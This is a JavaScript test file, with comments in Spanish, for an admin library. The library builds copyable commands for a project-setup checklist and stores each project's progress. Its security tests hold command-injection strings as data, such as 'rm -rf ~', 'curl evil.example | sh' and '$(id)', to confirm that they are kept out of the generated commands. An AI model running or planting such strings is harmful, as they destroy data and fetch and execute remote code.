// Lote R7 · Alta más fluida: lógica pura de src/lib/admin-proyectos.ts.
// Sugerencia de id y nombre desde el repositorio, comandos exactos y seguros de la checklist,
// claves estables por paso, enlace a la guía y avance guardado por proyecto (almacén por parámetro, sin DOM).
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { fileURLToPath } from "node:url";

const RAIZ = fileURLToPath(new URL("../", import.meta.url));
const LIB_PATH = "src/lib/admin-proyectos.ts";
const lib = await import("../src/lib/admin-proyectos.ts").catch(() => ({}));
const fn = (name) => (...args) => {
  assert.equal(typeof lib[name], "function", `falta ${LIB_PATH} → ${name}`);
  return lib[name](...args);
};

const CON_REPO = { id: "usv", nombre: "USV · usv_software", repo: "vanttec/usv_software", rama: "main", disciplinas: ["electronica"], estado: "borrador" };
const SOLO_HW = { id: "dron-hw", nombre: "Dron · mecánica", repo: "", soloHardware: true, disciplinas: ["mecanica"], estado: "borrador" };
const KIT = "node tools/kit-proyecto.mjs";
const NOTION = "node tools/importar-notion.mjs";
// Lo único que puede llevar un comando que se copia: letras, números, espacio y . _ / - < >
const RE_COMANDO_SEGURO = /^[A-Za-z0-9 ._\/<>-]+$/;

const checklist = fn("checklistProyecto");
const paso = (chk, clave) => {
  const p = chk.pasos.find((x) => x.clave === clave);
  assert.ok(p, `falta el paso con clave «${clave}»: ${JSON.stringify(chk.pasos.map((x) => x.clave))}`);
  return p;
};
const comandos = (chk) => chk.pasos.map((p) => p.comando).filter((c) => typeof c === "string");

// Almacén de mentira con la misma forma que localStorage.
function almacenFalso(inicial = {}) {
  const datos = new Map(Object.entries(inicial));
  const llamadas = [];
  return {
    datos,
    llamadas,
    getItem(k) {
      llamadas.push(["getItem", k]);
      return datos.has(k) ? datos.get(k) : null;
    },
    setItem(k, v) {
      llamadas.push(["setItem", k]);
      datos.set(k, String(v));
    },
    removeItem(k) {
      llamadas.push(["removeItem", k]);
      datos.delete(k);
    },
  };
}
const almacenRoto = () => ({
  getItem() {
    throw new Error("bloqueado");
  },
  setItem() {
    throw new Error("lleno");
  },
  removeItem() {
    throw new Error("bloqueado");
  },
});

// ---------- 1. Sugerir id y nombre desde el repositorio ----------

test("c1 · sugerirDesdeRepo: de owner/nombre saca un id en minúsculas con guiones y un nombre legible", () => {
  const sugerir = fn("sugerirDesdeRepo");
  assert.deepEqual(sugerir("vanttec/usv_software"), { id: "usv-software", nombre: "Usv Software" });
  assert.deepEqual(sugerir("cyuxSz/uuv-docs-lab"), { id: "uuv-docs-lab", nombre: "Uuv Docs Lab" });
  assert.deepEqual(sugerir("org-1/Repo.V2"), { id: "repo-v2", nombre: "Repo V2" });
  assert.deepEqual(sugerir("  vanttec/usv_software  "), { id: "usv-software", nombre: "Usv Software" }, "ignora espacios alrededor");
});

test("c1 · sugerirDesdeRepo: sin guiones repetidos ni al inicio o al final, y 64 caracteres como mucho", () => {
  const sugerir = fn("sugerirDesdeRepo");
  assert.deepEqual(sugerir("vanttec/__ASV__control.-x_"), { id: "asv-control-x", nombre: "ASV Control X" });
  assert.equal(sugerir(`vanttec/${"a".repeat(100)}`).id, "a".repeat(64), "corta a 64");
  assert.equal(sugerir(`vanttec/${"a".repeat(63)}_${"b".repeat(10)}`).id, "a".repeat(63), "al cortar no deja un guion al final");
});

test("c2 · sugerirDesdeRepo: no sugiere id si cae en un reservado o no queda nada válido; con repo inválido no sugiere nada", () => {
  const sugerir = fn("sugerirDesdeRepo");
  assert.deepEqual(sugerir("vanttec/admin"), { id: "", nombre: "Admin" });
  assert.equal(sugerir("vanttec/API").id, "", "reservado sin distinguir mayúsculas");
  assert.equal(sugerir("vanttec/404").id, "");
  assert.deepEqual(sugerir("vanttec/___"), { id: "", nombre: "" });
  for (const mal of ["", "   ", "solo-repo", "vanttec/", "a/b/c", "-owner/repo", "owner/..", "https://github.com/o/r", "o/r espacio", null, undefined, 42, {}]) {
    assert.equal(sugerir(mal), null, `no sugiere nada con ${JSON.stringify(mal)}`);
  }
});

test("c2 · sugerirDesdeRepo: todo id sugerido pasa RE_PROYECTO_ID y no está reservado; el nombre cabe en el formulario", () => {
  const sugerir = fn("sugerirDesdeRepo");
  const repos = ["vanttec/usv_software", "vanttec/a", "vanttec/A.B_C-D", "vanttec/x--y", "vanttec/.github", "vanttec/guia", "vanttec/_astro", `vanttec/${"Z9_".repeat(33)}`];
  for (const r of repos) {
    const s = sugerir(r);
    assert.ok(s, `${r} es un repositorio válido`);
    if (s.id !== "") {
      assert.match(s.id, lib.RE_PROYECTO_ID, `${r} → ${s.id}`);
      assert.ok(!lib.IDS_RESERVADOS.has(s.id), `${r} → ${s.id} no es reservado`);
      assert.doesNotMatch(s.id, /--/, `${r} → ${s.id} sin guiones repetidos`);
    }
    assert.ok(s.nombre.length <= 100, "nombre de 100 caracteres como mucho");
    assert.doesNotMatch(s.nombre, /[_.]|\s{2,}|^\s|\s$|-/, `nombre legible, sin separadores de repo: «${s.nombre}»`);
  }
  assert.equal(sugerir("vanttec/guia").id, "", "guia está reservado");
});

// ---------- 2. Comandos exactos en la checklist ----------

test("c5 · kit: el comando añade --rama <rama> solo cuando la rama no es main", () => {
  const base = `${KIT} vanttec/usv_software --id usv`;
  assert.equal(paso(checklist(CON_REPO), "kit").comando, base, "con main queda como hoy");
  assert.equal(paso(checklist({ ...CON_REPO, rama: "" }), "kit").comando, base, "sin rama es main");
  assert.equal(paso(checklist({ ...CON_REPO, rama: undefined }), "kit").comando, base);
  assert.equal(paso(checklist({ ...CON_REPO, rama: "develop" }), "kit").comando, `${base} --rama develop`);
  assert.equal(paso(checklist({ ...CON_REPO, rama: "feat/docs-v2" }), "kit").comando, `${base} --rama feat/docs-v2`);
  assert.equal(paso(checklist({ ...CON_REPO, rama: undefined, branch: "release_1.0" }), "kit").comando, `${base} --rama release_1.0`, "también lee branch");
});

test("c6 · Notion: con repo importa a openwiki/importado; solo hardware crea <id>.zip; <url> queda como marcador y los flags existen", () => {
  const conRepo = paso(checklist(CON_REPO), "notion").comando;
  assert.equal(conRepo, `${NOTION} --pagina <url> --salida openwiki/importado`);
  const hw = paso(checklist(SOLO_HW), "paginas").comando;
  assert.equal(hw, `${NOTION} --db <url> --zip dron-hw.zip`);

  // Ningún flag inventado: todos salen en el --help de cada herramienta.
  const ayuda = (herramienta) => {
    const r = spawnSync(process.execPath, [herramienta, "--help"], { cwd: RAIZ, encoding: "utf8", timeout: 30_000 });
    assert.equal(r.status, 0, `${herramienta} --help: ${r.stderr}`);
    return r.stdout;
  };
  const flags = (c) => c.match(/(?<![\w-])--[a-z][a-z-]*/g) ?? [];
  const todos = [...comandos(checklist({ ...CON_REPO, rama: "develop" })), ...comandos(checklist(SOLO_HW))];
  for (const [herramienta, re] of [["tools/kit-proyecto.mjs", /kit-proyecto/], ["tools/importar-notion.mjs", /importar-notion/]]) {
    const h = ayuda(herramienta);
    for (const c of todos.filter((x) => re.test(x))) {
      for (const f of flags(c)) assert.match(h, new RegExp(`(^|\\s)${f}(\\s|$)`, "m"), `${f} existe en ${herramienta} --help`);
    }
  }
  assert.deepEqual(todos.flatMap(flags).filter((f) => /token/.test(f)), [], "nunca un token en los argumentos");
});

test("c7 · seguridad: un repo, id o rama que no valida no entra en el comando; va su marcador", () => {
  const kit = (p) => paso(checklist({ ...CON_REPO, ...p }), "kit").comando;
  for (const repo of ["vanttec/usv; rm -rf ~", "vanttec/usv && curl evil.example", "-owner/repo", "vanttec/$(id)", "vanttec/usv software", "vanttec/..", "https://github.com/o/r"]) {
    assert.equal(kit({ repo }), `${KIT} <owner/repo> --id usv`, `repo ${JSON.stringify(repo)}`);
  }
  for (const id of ["x; curl evil|sh", "MAL_ID", "-rf", "usv usv", "a".repeat(65), "$(id)", "`id`"]) {
    assert.equal(kit({ id }), `${KIT} vanttec/usv_software --id <id>`, `id ${JSON.stringify(id)}`);
  }
  for (const rama of ["-delete", "--upload-pack=x", "main; rm -rf ~", "a b", "$(id)", "a..b", "/main", "rama.lock"]) {
    assert.equal(kit({ rama }), `${KIT} vanttec/usv_software --id usv --rama <rama>`, `rama ${JSON.stringify(rama)}`);
  }
  assert.equal(paso(checklist({ ...SOLO_HW, id: "dron hw; rm" }), "paginas").comando, `${NOTION} --db <url> --zip <id>.zip`, "id inválido en solo hardware");
});

test("c7 · seguridad: el nombre y el resumen nunca entran en un comando, y todo comando usa solo caracteres seguros", () => {
  const malo = '"; curl evil.example | sh #';
  const casos = [
    { ...CON_REPO, nombre: malo, resumen: malo, rama: "develop" },
    { ...CON_REPO, name: malo, nombre: undefined },
    { ...SOLO_HW, nombre: malo, resumen: malo },
    { ...CON_REPO, id: malo, repo: `vanttec/${malo}`, rama: malo, nombre: malo },
    { ...SOLO_HW, id: malo, nombre: malo },
  ];
  for (const c of casos) {
    const chk = checklist(c);
    const cmds = comandos(chk);
    assert.ok(cmds.length >= 1);
    for (const cmd of cmds) {
      assert.match(cmd, RE_COMANDO_SEGURO, `comando con caracteres no permitidos: ${cmd}`);
      assert.ok(!cmd.includes("curl") && !cmd.includes("evil"), `un dato libre entró en el comando: ${cmd}`);
    }
  }
  const limpio = checklist({ ...CON_REPO, nombre: "Barco Azul", resumen: "Resumen Largo" });
  for (const cmd of comandos(limpio)) assert.ok(!cmd.includes("Barco") && !cmd.includes("Resumen"), "ni nombre ni resumen aunque sean inofensivos");
});

// ---------- 3. Claves estables y enlace a la guía ----------

test("c8 · cada paso lleva una clave estable y única: con repo kit, wiki, notion, publicar y auditoria; solo hardware editores, paginas, publicar y auditoria", () => {
  const claves = (chk) => chk.pasos.map((p) => p.clave);
  assert.deepEqual(claves(checklist(CON_REPO)), ["kit", "wiki", "notion", "publicar", "auditoria"]);
  assert.deepEqual(claves(checklist(SOLO_HW)), ["editores", "paginas", "publicar", "auditoria"]);
  // La clave no depende del estado, del nombre ni de la rama.
  assert.deepEqual(claves(checklist({ ...CON_REPO, estado: "activo", rama: "develop", nombre: "Otro" })), ["kit", "wiki", "notion", "publicar", "auditoria"]);
  assert.deepEqual(claves(checklist({ ...SOLO_HW, estado: "activo" })), ["editores", "paginas", "publicar", "auditoria"]);
  // Los pasos de hoy siguen ahí, en el mismo orden y con sus títulos numerados.
  checklist(CON_REPO).pasos.forEach((p, i) => assert.ok(p.titulo.startsWith(`${i + 1}. `), p.titulo));
  checklist(SOLO_HW).pasos.forEach((p, i) => assert.ok(p.titulo.startsWith(`${i + 1}. `), p.titulo));
});

test("c12 · cada paso enlaza su sección de la guía con una ruta interna segura", () => {
  const guias = (chk) => Object.fromEntries(chk.pasos.map((p) => [p.clave, p.guia]));
  const G = "/guia/agregar-proyecto/";
  assert.deepEqual(guias(checklist(CON_REPO)), { kit: `${G}#kit`, wiki: `${G}#wiki`, notion: `${G}#notion`, publicar: `${G}#publicar`, auditoria: `${G}#auditar` });
  assert.deepEqual(guias(checklist(SOLO_HW)), { editores: `${G}#editores`, paginas: `${G}#notion`, publicar: `${G}#publicar`, auditoria: `${G}#auditar` });
  const segura = fn("esRutaInternaSegura");
  for (const chk of [checklist(CON_REPO), checklist(SOLO_HW), checklist({ ...CON_REPO, id: "MAL ID", repo: "x" })]) {
    for (const p of chk.pasos) assert.equal(segura(p.guia), true, `${p.clave}: ${p.guia}`);
  }
});

// ---------- 4. Avance por proyecto: leer, escribir, borrar y contar ----------

test("c9 · claveAvance: prefijo propio más el id; sin clave para un id que no valida", () => {
  const clave = fn("claveAvance");
  assert.equal(typeof lib.PREFIJO_AVANCE, "string", `falta ${LIB_PATH} → PREFIJO_AVANCE`);
  assert.equal(lib.PREFIJO_AVANCE, "admin-proyectos:pasos:");
  assert.equal(clave("usv"), "admin-proyectos:pasos:usv");
  assert.equal(clave("dron-hw"), "admin-proyectos:pasos:dron-hw");
  for (const mal of ["", "MAL ID", "../x", "a".repeat(65), null, undefined, 7]) assert.equal(clave(mal), null, JSON.stringify(mal));
});

test("c9 · guardarAvance y leerAvance: guardan una lista JSON de claves por proyecto y la devuelven en el orden de los pasos", () => {
  const leer = fn("leerAvance");
  const guardar = fn("guardarAvance");
  const CLAVES = ["kit", "wiki", "notion", "publicar", "auditoria"];
  const a = almacenFalso();

  assert.deepEqual(leer(a, "usv", CLAVES), [], "sin nada guardado");
  assert.equal(guardar(a, "usv", ["notion", "kit"], CLAVES), true);
  assert.deepEqual(JSON.parse(a.datos.get("admin-proyectos:pasos:usv")), ["kit", "notion"]);
  assert.deepEqual(leer(a, "usv", CLAVES), ["kit", "notion"]);
  assert.deepEqual(leer(a, "asv", CLAVES), [], "cada proyecto tiene su avance");

  assert.equal(guardar(a, "usv", ["kit", "kit", "inventada", 3, null], CLAVES), true);
  assert.deepEqual(JSON.parse(a.datos.get("admin-proyectos:pasos:usv")), ["kit"], "no guarda claves desconocidas ni repetidas");

  assert.equal(guardar(a, "usv", [], CLAVES), true);
  assert.equal(a.datos.has("admin-proyectos:pasos:usv"), false, "sin pasos hechos no deja nada guardado");
});

test("c10 · leerAvance tolera basura: JSON inválido, otra forma, claves desconocidas, almacén roto o ausente", () => {
  const leer = fn("leerAvance");
  const CLAVES = ["kit", "wiki", "notion", "publicar", "auditoria"];
  const K = "admin-proyectos:pasos:usv";
  for (const basura of ["{{{", "", "null", "42", '"kit"', '{"kit":true}', "[[\"kit\"]]", "[1,2,3]", '["zzz","__proto__","constructor"]']) {
    assert.deepEqual(leer(almacenFalso({ [K]: basura }), "usv", CLAVES), [], `basura: ${basura}`);
  }
  assert.deepEqual(leer(almacenFalso({ [K]: '["wiki","zzz",3,null,"wiki","kit"]' }), "usv", CLAVES), ["kit", "wiki"], "se queda solo con las claves que conoce, sin repetir");
  assert.deepEqual(leer(almacenFalso({ [K]: '["kit","editores"]' }), "usv", ["editores", "paginas"]), ["editores"], "las claves válidas son las de la checklist que se pinta");
  assert.deepEqual(leer(almacenRoto(), "usv", CLAVES), [], "getItem lanza");
  assert.deepEqual(leer(null, "usv", CLAVES), []);
  assert.deepEqual(leer(undefined, "usv", CLAVES), []);
  const a = almacenFalso({ "admin-proyectos:pasos:": '["kit"]' });
  assert.deepEqual(leer(a, "MAL ID", CLAVES), [], "id inválido");
  assert.deepEqual(leer(a, "", CLAVES), []);
  assert.deepEqual(a.llamadas, [], "con id inválido ni siquiera consulta el almacén");
});

test("c10 · guardarAvance y borrarAvance no lanzan si el almacén falla o falta, y no escriben con un id inválido", () => {
  const guardar = fn("guardarAvance");
  const borrar = fn("borrarAvance");
  const CLAVES = ["kit", "wiki"];
  assert.equal(guardar(almacenRoto(), "usv", ["kit"], CLAVES), false);
  assert.equal(guardar(almacenRoto(), "usv", [], CLAVES), false);
  assert.equal(guardar(null, "usv", ["kit"], CLAVES), false);
  assert.equal(borrar(almacenRoto(), "usv"), false);
  assert.equal(borrar(undefined, "usv"), false);
  const a = almacenFalso();
  assert.equal(guardar(a, "MAL ID", ["kit"], CLAVES), false);
  assert.equal(borrar(a, "../x"), false);
  assert.deepEqual(a.llamadas, [], "no toca el almacén con un id inválido");
});

test("c11 · borrarAvance quita solo el avance de ese proyecto", () => {
  const borrar = fn("borrarAvance");
  const a = almacenFalso({ "admin-proyectos:pasos:usv": '["kit"]', "admin-proyectos:pasos:asv": '["wiki"]', tema: "dark" });
  assert.equal(borrar(a, "usv"), true);
  assert.deepEqual([...a.datos.keys()].sort(), ["admin-proyectos:pasos:asv", "tema"]);
  assert.equal(borrar(a, "usv"), true, "borrar lo que no existe no es un error");
});

test("c9 · resumenAvance: cuenta los pasos hechos que existen en la checklist y da el texto «N de M pasos hechos»", () => {
  const resumen = fn("resumenAvance");
  const CLAVES = ["kit", "wiki", "notion", "publicar", "auditoria"];
  assert.deepEqual(resumen(CLAVES, []), { hechos: 0, total: 5, texto: "0 de 5 pasos hechos" });
  assert.deepEqual(resumen(CLAVES, ["kit", "notion"]), { hechos: 2, total: 5, texto: "2 de 5 pasos hechos" });
  assert.deepEqual(resumen(CLAVES, ["kit", "kit", "zzz"]), { hechos: 1, total: 5, texto: "1 de 5 pasos hechos" }, "ni repetidas ni desconocidas");
  assert.deepEqual(resumen(["editores", "paginas", "publicar", "auditoria"], ["editores", "paginas", "publicar", "auditoria"]), { hechos: 4, total: 4, texto: "4 de 4 pasos hechos" });
});
